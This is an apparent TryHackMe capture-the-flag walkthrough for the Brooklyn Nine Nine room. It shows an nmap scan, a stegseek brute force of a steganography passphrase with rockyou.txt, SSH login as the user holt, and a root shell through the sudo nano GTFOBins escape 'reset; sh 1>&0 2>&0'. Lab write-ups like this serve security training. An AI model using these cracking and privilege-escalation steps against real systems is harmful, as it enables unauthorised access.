# try hackme walkthrough Brooklyn99

# TryHackMe: Brooklyn Nine Nine — Walkthrough

**Difficulty:** Easy
**Category:** Steganography, GTFOBins Privilege Escalation

## Overview

This room involves enumerating a web server, finding a hidden file inside an image via steganography, cracking the passphrase to extract a password, using that password to SSH in as a low-privilege user, and finally escalating to root through a misconfigured `sudo` rule.

---

## Step 1: Nmap Scan

Start with a full port scan to identify open services.

```bash
nmap -sC -sV -p- <target-ip>
```

**Results:**

- Port 21 — FTP
- Port 22 — SSH
- Port 80 — HTTP

Three services open — HTTP is usually the best starting point on easy boxes, so head there first.

---

## Step 2: Web Enumeration

Browse to the site on port 80:

```bash
http://<target-ip>
```

An image is visible on the page. Downloading it and inspecting the page source (View Source) reveals a comment hinting that the image contains hidden data using **steganography**.

Download the image locally:

```bash
wget http://<target-ip>/<image-name>.jpg
```

---

## Step 3: Extracting Hidden Data with Steghide

```bash
steghide info <image-name>.jpg
```

This confirms the image has an embedded file, but extracting it requires a **passphrase**:

```bash
steghide extract -sf <image-name>.jpg
```

Since the passphrase isn't known, brute-force it using **stegseek** with the `rockyou.txt` wordlist:

```bash
stegseek <image-name>.jpg /usr/share/wordlists/rockyou.txt
```

Stegseek cracks the passphrase and automatically extracts the hidden file.

---

## Step 4: Reading the Extracted File

The extracted file contains a **password for the user `holt`**.

```bash
cat <extracted-file>
```

---

## Step 5: SSH Login

Use the recovered credentials to log in over SSH:

```bash
ssh holt@<target-ip>
```

Once logged in, grab the first flag:

```bash
cat user.txt
```

---

## Step 6: Privilege Escalation Enumeration

Check what commands the current user can run as root:

```bash
sudo -l
```

**Finding:** `holt` can run `nano` as root without a password — a classic misconfiguration.

---

## Step 7: Exploiting `sudo nano` via GTFOBins

Checking [GTFOBins](https://gtfobins.github.io/gtfobins/nano/) for `nano` under the `sudo` entry shows how to break out into a root shell.

```bash
sudo nano
```

Inside nano, press `Ctrl+R` then `Ctrl+X`, and enter:

```bash
reset; sh 1>&0 2>&0
```

This spawns a root shell.

---

## Step 8: Root Flag

With root access, read the final flag:

```bash
cat /root/root.txt
```

---

##